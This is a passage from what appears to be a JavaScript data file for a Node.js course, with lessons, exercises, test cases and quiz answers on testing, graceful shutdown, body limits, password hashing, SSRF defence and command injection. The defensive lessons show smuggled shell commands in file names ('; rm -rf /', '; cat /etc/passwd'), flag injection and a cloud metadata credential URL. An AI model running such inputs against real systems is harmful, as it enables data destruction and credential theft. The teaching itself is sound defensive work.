          commonMistakes: ['Putting `server.close()` after `assert(...)` without `t.after(...)` leaves ports dangling if assertions throw!', 'Importing loose `node:assert` accidentally passing `1 == "1"`.'],
          terminology: [
            { term: 'node:assert/strict', definition: 'Built-in assertion library enforcing strict `===` and deep equality semantics.' },
            { term: 't.after() Cleanup Hook', definition: 'Per-test teardown hook guaranteed to execute even when earlier assertions fail.' }
          ],
          code: `function strictDeepEqual(a, b) {\n  return JSON.stringify(a) === JSON.stringify(b);\n}\nconsole.log('1 vs "1" strict:', Object.is(1, '1'));\nconsole.log('deep ok:', strictDeepEqual({ id: 1, roles: ['admin'] }, { id: 1, roles: ['admin'] }));`,
          expectedOutput: '1 vs "1" strict: false\ndeep ok: true',
          lineByLine: [
            { line: "Object.is(1, '1')", explanation: 'Strict assertions reject coerced `' + '1 == "1"' + '` bugs cleanly.' }
          ],
          exercise: {
            title: 'Strict Equality Assertion Guard',
            question: 'Write `strictAssertEq(a, b)` comparing type AND value cleanly (`stdin`: `1|"1"` -> `FAIL`, `5|5` -> `PASS`, `"hi"|"hi"` -> `PASS`).',
            requirements: ['Parse JSON values safely with `JSON.parse` so `"1"` stays string and `1` stays number', 'Compare strictly with `Object.is`'],
            starterCode: `function strictAssertEq(rawA, rawB) {\n  // TODO\n}\nconst [a, b] = (stdin || '1|"1"').trim().split('|');\nconsole.log(strictAssertEq(a, b));`,
            hint: 'Parse via `JSON.parse(rawA)` and `JSON.parse(rawB)`, compare `Object.is(x, y)`.',
            testCases: [
              { input: '1|"1"', expectedOutput: 'FAIL' },
              { input: '5|5', expectedOutput: 'PASS' }
            ],
            solutionCode: `function strictAssertEq(rawA, rawB) {\n  const x = JSON.parse(rawA);\n  const y = JSON.parse(rawB);\n  return Object.is(x, y) ? 'PASS' : 'FAIL';\n}\nconst [a, b] = (stdin || '1|"1"').trim().split('|');\nconsole.log(strictAssertEq(a, b));`,
            solutionExplanation: 'Prevents classic weak-equality test false-positives caught by `node:assert/strict`.'
          },
          mcqs: [
            { q: 'Why MUST you import `"node:assert/strict"` instead of `"node:assert"` in modern Node tests?', opts: ['Faster disk', 'Legacy `assert.equal(1, "1")` uses loose `==` and PASSES mismatched types silently—strict enforces `===` cleanly!', 'Works on Windows only', 'Adds HTML'], ans: 1, exp: 'Saves embarrassing false-green assertions in production libraries.' },
            { q: 'Best pattern guaranteeing a test HTTP `server.close()` STILL runs even when an earlier `assert.strictEqual` fails mid-test?', opts: ['Put `.close()` on last line', 'Register `t.after(() => server.close())` right after opening the server cleanly!', 'Exit Node', 'Catch and ignore error'], ans: 1, exp: 'Prevents `EADDRINUSE` cascading test crashes!' },
            { q: 'Node CLI command executing every `*.test.js` file across folders with ZERO external npm packages?', opts: ['`node run test`', '`node --test`!', '`npm test --native`', '`npx node-spec`'], ans: 1, exp: 'Also supports `--watch` and `--experimental-test-coverage` cleanly!' },
            { q: 'How do unit tests verify backoff timers cleanly in <5ms instead of sleeping real 30 seconds?', opts: ['Real `setTimeout`', 'Enable `t.mock.timers.enable({ apis: ["setTimeout"] })` and call `t.mock.timers.tick(30000)`!', 'Skip timer tests', 'Mock `Date` only'], ans: 1, exp: 'Deterministic zero-wait time testing built natively into `node:test`.' },
            { q: 'Where should integration specs bind ephemeral test HTTP ports cleanly so parallel CI jobs never collide on port `3000`?', opts: ['Hardcode `3000`', 'Listen on port `0` (`server.listen(0)` -> OS assigns guaranteed free ephemeral port)!', 'Random `3000 + Math.random()`', 'Use `80`'], ans: 1, exp: 'Read actual bound port via `server.address().port` cleanly!' }
          ]
        }
      ]
    },
    {
      id: 'node-m2-http-security-process',
      title: 'Module 2: Production HTTP Servers, Security, Concurrency & Env Config',
      description: 'Master native node:http request/response streaming, body size caps, crypto password/JWT security, CORS & SSRF defenses, worker_threads, and graceful SIGTERM shutdown.',
      topics: [
        {
          id: 'node-middleware-prod',
          title: 'Production Middleware, Graceful Shutdown (`SIGTERM`) & Request Timeouts',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 22,
          subtopics: ['Handling SIGTERM / SIGINT cleanly', 'Draining active in-flight HTTP requests', 'Slowloris header/request timeouts', 'Avoiding immediate process.exit(0)'],
          shortSummary: 'Shut down Node HTTP servers gracefully on `SIGTERM`: stop accepting new connections via `server.close()`, honor timeout ceilings, drain DB pools, and exit cleanly.',
          whyImportant: 'Calling `process.exit(0)` immediately on `SIGTERM` kills active user checkouts and DB transactions mid-flight during zero-downtime deploys on Docker/Kubernetes/Vercel!',
          realWorldUse: 'Zero-downtime Docker rolling deploys, `/readyz` health checks, and reverse proxy resiliency.',
          explanation: [
            'During rolling deploys, orchestrators send `SIGTERM` then allow ~10–30s grace before force-killing with `SIGKILL`.',
            'Immediately flip `/healthz` readiness false, call `server.close()`, enforce `requestTimeout` / `headersTimeout` against slow-client DoS, close DB/Redis pools inside close callbacks, then exit cleanly!'
          ],
          howItWorks: 'Guarding `server.close()` with a `.unref()` safety force-timeout guarantees stuck keep-alive sockets never stall deploys forever past orchestrator deadlines.',
          syntax: `process.on('SIGTERM', () => {\n  server.close(async () => { await db.end(); process.exit(0); });\n});`,
          keyRules: ['Set `server.requestTimeout` and `server.headersTimeout` against slow-client DoS.', 'Drain HTTP sockets + DB pools gracefully on `SIGTERM` with a `.unref()` max-wait fallback timer.'],
          commonMistakes: ['Calling `process.exit(0)` immediately inside `SIGTERM` listener slices off live users mid-checkout!', 'Setting `server.keepAliveTimeout` SHORTER than upstream AWS ALB / Nginx load balancer timeouts causes random `502 Bad Gateway` race errors!'],
          terminology: [
            { term: 'keepAliveTimeout Race', definition: 'Random 502 error triggered when Node closes idle keep-alive sockets slightly BEFORE an upstream load balancer (set Node slightly longer cleanly!).' },
            { term: 'Graceful Drain', definition: 'Stopping new listeners via `server.close()` while letting in-flight requests finish cleanly prior to exiting.' }
          ],
          code: `function runGracefulShutdown(inFlightRequests, graceMs, reqDurationMs) {\n  if (inFlightRequests === 0) return { drained: true, code: 0 };\n  const ok = reqDurationMs <= graceMs;\n  return { acceptingNew: false, drained: ok, exitCode: ok ? 0 : 1 };\n}\nconsole.log('clean drain:', JSON.stringify(runGracefulShutdown(3, 10000, 450)));\nconsole.log('hung force kill:', JSON.stringify(runGracefulShutdown(2, 10000, 15000)));`,
          expectedOutput: 'clean drain: {"acceptingNew":false,"drained":true,"exitCode":0}\nhung force kill: {"acceptingNew":false,"drained":false,"exitCode":1}',
          lineByLine: [
            { line: 'acceptingNew: false', explanation: 'Stops accepting fresh incoming TCP requests immediately on `SIGTERM`.' },
            { line: 'reqDurationMs <= graceMs', explanation: 'Exits `0` after active responses drain cleanly, forcing `1` if hung past budget.' }
          ],
          exercise: {
            title: 'Keep-Alive ALB Timeout Validator',
            question: 'Return `"502_RACE_BUG"` if `nodeKeepAliveMs <= proxyIdleMs`, else `"SAFE_KEEPALIVE"` (`stdin`: `5000:60000` -> `502_RACE_BUG`, `65000:60000` -> `SAFE_KEEPALIVE`).',
            requirements: ['Verify Node keep-alive timeout exceeds upstream load-balancer timeout cleanly', 'Read `nodeMs:proxyMs` from `stdin`'],
            starterCode: `function checkKeepAlive(nodeMs, proxyMs) {\n  // TODO\n}\nconst [n, p] = (stdin || '5000:60000').trim().split(':').map(Number);\nconsole.log(checkKeepAlive(n, p));`,
            hint: 'Return `nodeMs > proxyMs ? "SAFE_KEEPALIVE" : "502_RACE_BUG"`.',
            testCases: [
              { input: '5000:60000', expectedOutput: '502_RACE_BUG' },
              { input: '65000:60000', expectedOutput: 'SAFE_KEEPALIVE' }
            ],
            solutionCode: `function checkKeepAlive(nodeMs, proxyMs) {\n  return nodeMs > proxyMs ? 'SAFE_KEEPALIVE' : '502_RACE_BUG';\n}\nconst [n, p] = (stdin || '5000:60000').trim().split(':').map(Number);\nconsole.log(checkKeepAlive(n, p));`,
            solutionExplanation: 'Prevents spurious AWS ALB/Nginx 502 errors caused by Node closing keep-alive sockets early.'
          },
          mcqs: [
            { q: 'Why do Kubernetes/AWS ALB deployments suffer sporadic HTTP `502 Bad Gateway` errors when Node default `server.keepAliveTimeout` (`5s`) is SHORTER than AWS ALB’s `60s` timeout?', opts: ['SSL crash', 'Node closes the reused socket at second 5 just as the upstream proxy forwards a fresh request onto it—set Node `keepAliveTimeout` cleanly above ALB (`65000ms`)!', 'No DNS', 'Full disk'], ans: 1, exp: 'Also bump `server.headersTimeout` slightly above `keepAliveTimeout` cleanly!' },
            { q: 'Bug caused by `process.on("SIGTERM", () => process.exit(0))` during production deploys?', opts: ['No restart', 'Terminates open HTTP uploads and half-committed DB queries immediately instead of draining via `server.close()`!', 'Runs slowly', 'Clears logs'], ans: 1, exp: 'Stop accepting new traffic first cleanly, finish active requests, close DB pools, then exit.' },
            { q: 'Why call `.unref()` on a 10-second `setTimeout(() => process.exit(1), 10000)` safety net inside `SIGTERM`?', opts: ['Deletes timer', 'If all sockets & DB connections close happily in `300ms`, Node exits immediately at `300ms` rather than idling pointlessly for 10 seconds!', 'Doubles delay', 'Blocks signals'], ans: 1, exp: 'Clean fast shutdown with a guaranteed forced bailout if clients hang.' },
            { q: 'Why NEVER rely on `uncaughtException` handlers to keep serving broken Express/Node traffic blindly forever?', opts: ['Fast GC', 'Corrupted half-initialized module/DB state persists subtly—log the fatal error cleanly, initiate shutdown drain, and let PM2/K8s restart cleanly!', 'Disables logs', 'Throws 404'], ans: 1, exp: 'Clean crash-restart preserves memory safety.' },
            { q: 'Node `http.Server` timeout property blocking Slowloris attackers dripping HTTP headers 1 byte every 5 seconds?', opts: ['`server.headersTimeout` + `server.requestTimeout`!', '`setTimeout(0)`', '`maxAge`', '`cors`'], ans: 1, exp: 'Protects worker sockets automatically against slow header attacks.' }
          ]
        },
        {
          id: 'node-http-body-limits',
          title: 'Native `node:http` Request Streaming, Max Body Caps & JSON Errors',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Accumulating request body chunks safely', 'Aborting payloads exceeding 1MB limit', 'Guarding JSON.parse SyntaxError 400', 'Content-Length mismatch checks'],
          shortSummary: 'Buffer small JSON HTTP request bodies safely in native Node by capping cumulative incoming bytes cleanly (`413 Payload Too Large`) and handling invalid JSON (`400`).',
          whyImportant: 'Reading unlimited `req.on("data", ...)` chunks without checking cumulative length lets one single 2GB curl POST exhaust server RAM and OOM-crash the process!',
          realWorldUse: 'Webhook receivers, lightweight Node microservices, and body-parser security.',
          explanation: [
            'Track `totalBytes += chunk.byteLength` on EVERY incoming chunk—never rely solely on caller `Content-Length` header which can be forged or absent (`Transfer-Encoding: chunked`)!',
            'Immediately destroy the request (`req.destroy()`) cleanly and return HTTP `413` the instant `totalBytes > maxBytes`, wrapping `JSON.parse` strictly in `try/catch` (`400 Bad Request`).'
          ],
          howItWorks: 'Checking byte ceiling BEFORE storing chunks keeps heap usage strictly capped even under hostile payload floods.',
          syntax: `for await (const chunk of req) {\n  bytes += chunk.byteLength;\n  if (bytes > MAX_BYTES) return sendError(413, 'Payload too large');\n  chunks.push(chunk);\n}`,
          keyRules: ['Count real received `chunk.byteLength` rather than trusting `Content-Length` headers.', 'Return `400 Bad Request` on malformed JSON instead of crashing the worker with `500`.'],
          commonMistakes: ['Concatenating string `body += chunk` endlessly without a max-byte guard opens trivial OOM DoS attacks!', 'Omitting `try/catch` around `JSON.parse(body)`.'],
          terminology: [
            { term: '413 Payload Too Large', definition: 'HTTP status emitted immediately once streamed request bytes exceed configured API ceiling.' },
            { term: 'Chunked OOM Defense', definition: 'Accumulating `chunk.byteLength` dynamically so un-lengthed streams abort early cleanly.' }
          ],
          code: `function parseJsonBodyBounded(chunks, maxBytes) {\n  let size = 0;\n  for (const c of chunks) {\n    size += c.length;\n    if (size > maxBytes) return { status: 413, error: 'Payload too large' };\n  }\n  try {\n    return { status: 200, data: JSON.parse(chunks.join('')) };\n  } catch {\n    return { status: 400, error: 'Invalid JSON' };\n  }\n}\nconsole.log('too big:', JSON.stringify(parseJsonBodyBounded(['{"a":"', 'x'.repeat(200), '"}'], 100)));\nconsole.log('bad json:', JSON.stringify(parseJsonBodyBounded(['{oops'], 100)));`,
          expectedOutput: 'too big: {"status":413,"error":"Payload too large"}\nbad json: {"status":400,"error":"Invalid JSON"}',
          lineByLine: [
            { line: 'if (size > maxBytes) return { status: 413', explanation: 'Stops accumulating further chunks cleanly once limit crosses.' }
          ],
          exercise: {
            title: 'Bounded JSON Body Parser',
            question: 'Write `parseBounded(raw, maxBytes)` returning `"413"` if `raw.length > maxBytes`, `"400"` on invalid JSON, else `"200:" + Object.keys(obj).length` (`stdin`: `10|{"a":1}` -> `200:1`).',
            requirements: ['Enforce size cap BEFORE attempting `JSON.parse`', 'Catch invalid JSON returning `"400"` cleanly'],
            starterCode: `function parseBounded(maxBytes, raw) {\n  // TODO\n}\nconst [m, r] = (stdin || '20|{"a":1}').trim().split('|');\nconsole.log(parseBounded(Number(m), r));`,
            hint: 'Check `raw.length > maxBytes` first, then `try { const o = JSON.parse(raw); ... } catch { return "400"; }`.',
            testCases: [
              { input: '20|{"a":1}', expectedOutput: '200:1' },
              { input: '4|{"a":1}', expectedOutput: '413' },
              { input: '20|{bad', expectedOutput: '400' }
            ],
            solutionCode: `function parseBounded(maxBytes, raw) {\n  if (raw.length > maxBytes) return '413';\n  try {\n    const obj = JSON.parse(raw);\n    return '200:' + Object.keys(obj).length;\n  } catch {\n    return '400';\n  }\n}\nconst [m, r] = (stdin || '20|{"a":1}').trim().split('|');\nconsole.log(parseBounded(Number(m), r));`,
            solutionExplanation: 'Protects API endpoints cleanly from OOM body floods and malformed JSON crashes.'
          },
          mcqs: [
            { q: 'Why NEVER trust `req.headers["content-length"]` alone to guard incoming JSON upload sizes in Node?', opts: ['Wrong case', 'Chunked `Transfer-Encoding: chunked` requests omit `content-length`, and malicious clients can spoof smaller header values!', 'Parsed as string', 'Always missing'], ans: 1, exp: 'Count real streamed `chunk.byteLength` in code cleanly.' },
            { q: 'HTTP status code returning cleanly when `JSON.parse(body)` throws `SyntaxError`?', opts: ['`500 Internal Server Error`', '`400 Bad Request` cleanly notifying the caller their payload JSON is malformed!', '`404 Not Found`', '`200` empty'], ans: 1, exp: 'Client payload mistakes are 4xx, never noisy 5xx alerts.' },
            { q: 'Security bug if accumulating body chunks as `let s = ""; req.on("data", c => s += c)` cleanly without checking byte count?', opts: ['Slow string', 'OOM DoS vulnerability: one giant payload exhausts Node heap memory and crashes the server!', 'Splits UTF-8 cleanly', 'Invalid JS'], ans: 1, exp: 'Check limit incrementally AND concatenate `Buffer.concat(chunks)` or `req.destroy()` early.' },
            { q: 'HTTP status code emitted when a request body exceeds allowed size limits (`1MB`) cleanly?', opts: ['`401`', '`413 Payload Too Large`!', '`403`', '`502`'], ans: 1, exp: 'Standard RFC semantic status code.' },
            { q: 'Why verify `Content-Type: application/json` explicitly on JSON mutation endpoints before parsing?', opts: ['Looks neat', 'Prevents accidental plain-text/CSRF form content-type bypasses cleanly!', 'Faster TCP', 'Removes headers'], ans: 1, exp: 'Return `415 Unsupported Media Type` or `400` cleanly if invalid.' }
          ]
        },
        {
          id: 'node-crypto-hashing-secrets',
          title: 'Cryptography in `node:crypto`: Passwords (`scrypt`), Timing-Safe & CSPRNG',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Never use Math.random() for tokens', 'scrypt/Argon2 salted password hashing (never SHA256!)', 'timingSafeEqual constant-time checks', 'Per-user random 16-byte salts'],
          shortSummary: 'Hash passwords slowly with per-user random salts (`crypto.scrypt`), verify API tokens in constant time with `timingSafeEqual`, and mint secrets strictly via `crypto.randomBytes`.',
          whyImportant: 'Using fast `SHA-256` for passwords lets modern GPUs crack billions of passwords/second, and `===` string checks leak secret API keys via timing attacks!',
          realWorldUse: 'Authentication password hashes, session cookies, webhook HMAC checks, and reset tokens.',
          explanation: [
            'Use `crypto.randomBytes(32).toString("base64url")` or `crypto.randomUUID()` for session tokens—NEVER predictable `Math.random()`.',
            'Hash passwords strictly with `crypto.scrypt` (or Argon2id) paired with a fresh random 16-byte salt stored cleanly alongside the derived key—NEVER plain MD5/SHA-256!'
          ],
          howItWorks: 'Always check buffer lengths match before invoking `crypto.timingSafeEqual(bufA, bufB)` (`timingSafeEqual` throws `RangeError` if byte lengths differ!).',
          syntax: `// Session token: crypto.randomBytes(32).toString('base64url')\n// Password KDF: crypto.scrypt(password, salt, 64, cb)`,
          keyRules: ['Generate security tokens strictly via `node:crypto` CSPRNG (`randomBytes`, `randomUUID`).', 'Hash user passwords strictly with `scrypt`/Argon2id + unique per-user salts, never fast SHA-256.'],
          commonMistakes: ['Comparing webhook HMAC hex strings via `sig === expected` leaks bytes via timing!', 'Passing unequal length Buffers into `timingSafeEqual` throws runtime `RangeError` crash!'],
          terminology: [
            { term: 'Password KDF (scrypt / Argon2)', definition: 'Memory-hard slow key-derivation function resisting GPU brute-force password cracking.' },
            { term: 'Constant-Time Compare', definition: 'Checking equal-length digests in uniform CPU time regardless of where bytes mismatch.' }
          ],
          code: `function timingSafeMockCompare(a, b) {\n  if (a.length !== b.length) return false;\n  let diff = 0;\n  for (let i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);\n  return diff === 0;\n}\nconsole.log('match:', timingSafeMockCompare('v1_abc', 'v1_abc'));\nconsole.log('diff:', timingSafeMockCompare('v1_abc', 'v1_abx'));`,
          expectedOutput: 'match: true\ndiff: false',
          lineByLine: [
            { line: 'diff |= a.charCodeAt(i) ^ b.charCodeAt(i)', explanation: 'Inspects every character cleanly without early-return timing leakage when lengths match.' }
          ],
          exercise: {
            title: 'Crypto Algorithm Hygiene Classifier',
            question: 'Return `"SAFE_KDF"` for `"scrypt"` / `"argon2id"`, `"UNSAFE_FAST_HASH"` for `"sha256-pw"` / `"md5-pw"`, and `"USE_RANDOMBYTES"` for `"math-random"` (`stdin`).',
            requirements: ['Reject weak password hashes and non-CSPRNG generators cleanly', 'Read token from `stdin`'],
            starterCode: `function cryptoCheck(algo) {\n  // TODO\n}\nconsole.log(cryptoCheck((stdin || 'sha256-pw').trim()));`,
            hint: 'Classify `scrypt`/`argon2id` safe; reject fast password hashes and `math-random`.',
            testCases: [
              { input: 'sha256-pw', expectedOutput: 'UNSAFE_FAST_HASH' },
              { input: 'scrypt', expectedOutput: 'SAFE_KDF' },
              { input: 'math-random', expectedOutput: 'USE_RANDOMBYTES' }
            ],
            solutionCode: `function cryptoCheck(algo) {\n  if (algo === 'scrypt' || algo === 'argon2id') return 'SAFE_KDF';\n  if (algo === 'math-random') return 'USE_RANDOMBYTES';\n  return 'UNSAFE_FAST_HASH';\n}\nconsole.log(cryptoCheck((stdin || 'sha256-pw').trim()));`,
            solutionExplanation: 'Prevents weak password storage and predictable PRNG session token flaws.'
          },
          mcqs: [
            { q: 'Why NEVER store user password hashes with `crypto.createHash("sha256")`—even with salt?', opts: ['Produces wrong length', 'SHA-256 computes billions of hashes per second on GPUs—ALWAYS use memory-hard slow KDFs (`scrypt`, `Argon2id`, `bcrypt`)!', 'Only hashes numbers', 'Crashes Node'], ans: 1, exp: 'Memory-hard slow KDFs defeat GPU password cracking completely.' },
            { q: 'Runtime trap when calling `crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(expected))` directly on unvalidated headers?', opts: ['Auto pads', 'Throws `RangeError` crashing if `sig` length differs from `expected`—verify matching `byteLength` cleanly BEFORE calling `timingSafeEqual`!', 'Returns `true`', 'Runs slow'], ans: 1, exp: 'Check `if (a.length !== b.length) return false;` first cleanly.' },
            { q: 'Why NEVER mint password-reset URLs or session IDs using `Math.random().toString(36)`?', opts: ['Contains invalid chars', '`Math.random()` uses predictable xorshift PRNG state—always use `crypto.randomBytes(32)` or `crypto.randomUUID()`!', 'Too short', 'Throws error'], ans: 1, exp: 'CSPRNG randomness prevents token prediction attacks.' },
            { q: 'Rule on database password salts when hashing with `node:crypto` `scrypt`?', opts: ['Share one global string salt', 'Generate a unique fresh `randomBytes(16)` salt PER USER stored cleanly as `${salt}:${hash}`!', 'Omit salt completely', 'Use email lowercase'], ans: 1, exp: 'Unique per-user salts foil precomputed rainbow tables cleanly.' },
            { q: 'Why hash opaque long-lived API keys / password reset tokens with `SHA-256` BEFORE storing them in Postgres (while returning plaintext once)?', opts: ['Saves 2 bytes', 'If DB snapshots leak, hashed opaque high-entropy API tokens cannot be impersonated directly!', 'Speeds JSON', 'Disables SQL'], ans: 1, exp: 'High-entropy 256-bit random API tokens hash safely with SHA-256 (unlike low-entropy human passwords!).' }
          ]
        },
        {
          id: 'node-fetch-ssrf-resilience',
          title: 'HTTP Clients (`fetch` + `AbortSignal.timeout`), Retries & SSRF Defense',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Always timeout outbound fetch()', 'SSRF protection against 127.0.0.1 / 169.254.169.254', 'Disabling untrusted redirects on SSRF', 'Env & secret hygiene'],
          shortSummary: 'Guard every backend `fetch()` cleanly with `AbortSignal.timeout(ms)` against hanging downstream services and block Server-Side Request Forgery (SSRF) against private IPs.',
          whyImportant: 'An outbound `fetch(userProvidedWebhookUrl)` without SSRF validation lets attackers read `http://169.254.169.254/latest/meta-data/` cloud credentials or probe `http://127.0.0.1`!',
          realWorldUse: 'Webhook test dispatchers, link preview fetchers, and payment provider integrations.',
          explanation: [
            'Attach `{ signal: AbortSignal.timeout(5000) }` onto EVERY external backend `fetch()` so a hanging third-party API never stalls Node workers indefinitely.',
            'Before fetching user-supplied URLs (webhooks, avatar URLs), strictly require `https:`, reject loopback/private IPv4/IPv6 ranges (`127.*`, `10.*`, `169.254.*`, `192.168.*`, `::1`), AND check redirects (`redirect: "error"` or revalidate redirect hops!).'
          ],
          howItWorks: 'Preventing `302` open redirects into internal metadata IPs cleanly stops sneaky second-hop SSRF bypasses.',
          syntax: `const res = await fetch(validatedHttpsUrl, { signal: AbortSignal.timeout(4000), redirect: 'error' });`,
          keyRules: ['Set explicit `AbortSignal.timeout(ms)` on every external backend `fetch()`.', 'Validate protocol `https:`, reject private/loopback IPs, and set `redirect: "error"` (or re-validate redirects) on user URL fetches!'],
          commonMistakes: ['Validating initial URL hostname cleanly then allowing `fetch()` to follow a `302` redirect straight into `http://169.254.169.254`!', 'Checking `hostname !== "localhost"` only (attackers use `127.0.0.1`, `0.0.0.0`, `[::1]`, or `2130706433`!).'],
          terminology: [
            { term: 'SSRF (Server-Side Request Forgery)', definition: 'Vulnerability tricking backend servers into querying internal private networks or cloud metadata URLs.' },
            { term: 'AbortSignal.timeout(ms)', definition: 'Native Web/Node helper timing out hanging `fetch` requests cleanly without manual timers.' }
          ],
          code: `function isSafePublicHttpsUrl(raw) {\n  try {\n    const u = new URL(raw);\n    if (u.protocol !== 'https:') return false;\n    const h = u.hostname;\n    if (h === 'localhost' || h.startsWith('127.') || h.startsWith('10.') || h.startsWith('169.254.') || h.startsWith('192.168.') || h === '::1') return false;\n    return true;\n  } catch { return false; }\n}\nconsole.log('cloud meta:', isSafePublicHttpsUrl('http://169.254.169.254/latest'));\nconsole.log('public:', isSafePublicHttpsUrl('https://api.github.com/users/octocat'));`,
          expectedOutput: 'cloud meta: false\npublic: true',
          lineByLine: [
            { line: "h.startsWith('169.254.')", explanation: 'Blocks cloud IMDS metadata and private LAN ranges prior to outbound fetches.' }
          ],
          exercise: {
            title: 'SSRF Outbound URL Firewall',
            question: 'Write `ssrfCheck(url)` returning `"ALLOW"` strictly for `https://` public hosts (blocking `localhost`, `127.*`, `10.*`, `169.254.*`, `http:`), else `"BLOCK_SSRF"` (`stdin`).',
            requirements: ['Enforce `https:` scheme + private IP/localhost denial', 'Catch malformed strings as `"BLOCK_SSRF"`'],
            starterCode: `function ssrfCheck(raw) {\n  // TODO\n}\nconsole.log(ssrfCheck((stdin || 'https://169.254.169.254/').trim()));`,
            hint: 'Parse `new URL(raw)` cleanly inside `try/catch`, checking `protocol === "https:"` and forbidden prefixes.',
            testCases: [
              { input: 'https://169.254.169.254/', expectedOutput: 'BLOCK_SSRF' },
              { input: 'http://example.com', expectedOutput: 'BLOCK_SSRF' },
              { input: 'https://hooks.slack.com/x', expectedOutput: 'ALLOW' }
            ],
            solutionCode: `function ssrfCheck(raw) {\n  try {\n    const u = new URL(raw);\n    if (u.protocol !== 'https:') return 'BLOCK_SSRF';\n    const h = u.hostname;\n    if (h === 'localhost' || h === '0.0.0.0' || h.startsWith('127.') || h.startsWith('10.') || h.startsWith('169.254.') || h.startsWith('192.168.')) return 'BLOCK_SSRF';\n    return 'ALLOW';\n  } catch { return 'BLOCK_SSRF'; }\n}\nconsole.log(ssrfCheck((stdin || 'https://169.254.169.254/').trim()));`,
            solutionExplanation: 'Prevents user-supplied URLs from probing private VPC services or cloud credentials.'
          },
          mcqs: [
            { q: 'Why MUST outbound user-supplied URL fetches disable automatic redirects (`redirect: "error"`) or inspect every hop?', opts: ['Faster CSS', 'Attackers supply `https://good.com` which responds `302 Location: http://169.254.169.254/latest/meta-data` bypassing initial hostname checks!', 'No cookies', 'Saves RAM'], ans: 1, exp: 'DNS rebinding and `302` redirects bypass naive single-step hostname checks cleanly.' },
            { q: 'Single built-in Node 18+ fetch option preventing a hung third-party API from tying up requests forever?', opts: ['`wait: 3000`', '`signal: AbortSignal.timeout(5000)`!', '`keepAlive: false`', '`timeout: 5`'], ans: 1, exp: 'Cleanly cancels TCP/TLS stall with zero manual `clearTimeout` boilerplate.' },
            { q: 'Why do production SSRF checks resolve DNS IP addresses (blocking RFC1918 `10.0.0.0/8`, `127.0.0.0/8`, `169.254.0.0/16`) rather than just checking `url.hostname !== "localhost"`?', opts: ['No reason', 'Public domains like `localtest.me` or `127.0.0.1` resolve straight to loopback `127.0.0.1`!', 'Faster DNS', 'Smaller URL'], ans: 1, exp: 'Inspect resolved socket IP ranges cleanly right before connecting.' },
            { q: 'What happens if an API server tries retrying failed external `POST /charge` payments automatically on `AbortError` timeouts?', opts: ['Always safe', 'Without idempotency keys, you risk double-charging users whose first charge actually completed slowly!', 'Speeds SQL', 'Skips JSON'], ans: 1, exp: 'Attach idempotency keys or restrict blind retries strictly to `GET` reads!' },
            { q: 'Why NEVER leak `process.env` or raw `err.stack` inside production API JSON errors?', opts: ['Too big JSON', 'Exposes database credentials, file system structure, and framework versions directly to attackers!', 'Invalid UTF-8', 'Breaks headers'], ans: 1, exp: 'Log detailed stacks securely on server paired with opaque correlation `requestId`s.' }
          ]
        },
        {
          id: 'node-child-process-injection',
          title: 'Child Processes (`execFile` vs `exec`) & Eliminating Command Injection',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Why exec("convert " + file) is RCE!', 'Argument-array execFile / spawn safety', 'Strict shell: false defaults', 'Input allow-list regexes'],
          shortSummary: 'Execute OS binaries safely cleanly via `execFile(cmd, [arg1, arg2], { shell: false })` instead of shell-interpolated `exec()`, completely neutralizing command injection.',
          whyImportant: 'Calling `exec("ffmpeg -i " + userFile)` allows an attacker sending `foo.mp4; rm -rf /` to execute arbitrary OS shell commands with full server privileges (RCE)!',
          realWorldUse: 'PDF/image CLI wrappers (`ffmpeg`, `pdftotext`, `git` automation scripts).',
          explanation: [
            '`exec(commandString)` launches `/bin/sh -c ...`, interpreting `;`, `|`, `$()`, and backticks as live shell commands—NEVER pass untrusted strings to `exec()`!',
            'Use `execFile(bin, [userFile])` or `spawn(bin, args, { shell: false })` so OS `execve` hands arguments straight into `argv[]` literally without spawning a shell at all.'
          ],
          howItWorks: 'Notice on Windows `.cmd`/`.bat` scripts: prefer native JS libraries or explicitly allow-listed strict alphanumeric args (`^[a-zA-Z0-9._-]+$`) cleanly.',
          syntax: `import { execFile } from 'node:child_process';\n// SAFE: argv passed literally without shell interpolation!\nexecFile('git', ['show', '--stat', validatedSha], { timeout: 5000 });`,
          keyRules: ['NEVER use `child_process.exec()` with any user input—use `execFile()` / `spawn()` with `{ shell: false }`.', 'Always validate untrusted arguments strictly AND set `timeout` + `maxBuffer` limits!'],
          commonMistakes: ['Passing `shell: true` to `spawn()` throws away all argument-array injection safety!', 'Even in `execFile("git", ["diff", userArg])`, attackers can pass `--output=/tmp/x` flag injection unless prefixing `"--"` cleanly or allow-listing args!'],
          terminology: [
            { term: 'OS Command Injection (CWE-78)', definition: 'Critical RCE flaw where unsanitized characters (`;`, `&&`, `` `...` ``) execute unintended shell commands via `exec()`.' },
            { term: 'execFile Argument Vector', definition: 'Passing array arguments directly to OS `execve()` without invoking a shell interpreter.' }
          ],
          code: `function runSafeCliDispatch(useShellExec, args) {\n  if (useShellExec) return 'CRITICAL_RCE_RISK_USE_EXECFILE';\n  const flagSafe = args.every((a) => !a.startsWith('--'));\n  return flagSafe ? 'SAFE_ARGV:' + JSON.stringify(args) : 'WARN_FLAG_INJECTION';\n}\nconsole.log('shell exec:', runSafeCliDispatch(true, ['foo; cat /etc/passwd']));\nconsole.log('safe execFile:', runSafeCliDispatch(false, ['foo;bar.txt']));`,
          expectedOutput: 'shell exec: CRITICAL_RCE_RISK_USE_EXECFILE\nsafe execFile: SAFE_ARGV:["foo;bar.txt"]',
          lineByLine: [
            { line: 'SAFE_ARGV:["foo;bar.txt"]', explanation: 'With `execFile(..., { shell: false })`, `;` passes innocently as a literal filename string without launching shell commands!' }
          ],
          exercise: {
            title: 'CLI Safety & Option-Injection Guard',
            question: 'Write `checkCliCall(method, userArg)` returning `"RCE_SHELL"` if `method === "exec"`, `"FLAG_INJECTION"` if `userArg.startsWith("-")`, else `"SAFE"` (`stdin`: `execFile:--upload`).',
